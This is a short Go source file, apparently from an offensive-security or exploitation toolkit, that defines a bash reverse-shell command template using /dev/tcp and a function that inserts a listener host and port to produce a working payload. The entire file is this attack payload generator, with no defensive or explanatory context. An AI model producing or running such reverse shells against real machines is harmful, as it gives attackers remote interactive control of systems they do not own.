package reverse

import "fmt"

const (
	BashTCPRedirection = `bash -c 'bash &> /dev/tcp/%s/%d <&1'`
)

// TCPRedirection returns a bash reverse shell that connects back to lhost:lport.
func TCPRedirection(lhost string, lport int) string {
	return fmt.Sprintf(BashTCPRedirection, lhost, lport)
}
